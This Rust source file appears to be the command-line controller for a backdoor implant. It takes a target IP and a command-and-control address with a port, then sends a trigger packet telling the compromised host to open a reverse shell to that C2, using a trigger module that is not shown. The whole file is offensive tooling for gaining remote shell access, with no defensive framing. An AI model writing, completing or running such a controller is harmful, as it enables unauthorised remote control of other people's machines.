mod trigger;

use std::net::Ipv4Addr;
use std::process::exit;
use std::str::FromStr;

use trigger::{revshell_payload, send_trigger, ActionKind, DEFAULT_PORT};

fn parse_c2(s: &str) -> Result<(Ipv4Addr, u16), String> {
    let (ip, port) = match s.split_once(':') {
        Some((ip, p)) => {
            let port: u16 = p.parse().map_err(|_| format!("bad port: {p}"))?;
            (ip, port)
        }
        None => (s, DEFAULT_PORT),
    };
    let ip = Ipv4Addr::from_str(ip).map_err(|_| format!("bad ip: {ip}"))?;
    Ok((ip, port))
}

fn usage(prog: &str) {
    eprintln!("usage: {prog} <dst_ip> revshell [c2_ip[:port]]");
}

fn run() -> Result<(), String> {
    let args: Vec<String> = std::env::args().collect();
    if args.len() < 3 {
        usage(&args[0]);
        return Err("missing arguments".into());
    }

    let dst = Ipv4Addr::from_str(&args[1]).map_err(|_| "bad destination ip")?;
    if args[2] != "revshell" {
        return Err(format!("unknown action: {}", args[2]));
    }

    let c2 = args.get(3).map(String::as_str).unwrap_or("127.0.0.1");
    let (ip, port) = parse_c2(c2)?;
    send_trigger(dst, ActionKind::RevShell, &revshell_payload(ip, port))
        .map_err(|e| format!("send failed: {e}"))
}

fn main() {
    if let Err(e) = run() {
        eprintln!("error: {e}");
        exit(1);
    }
}
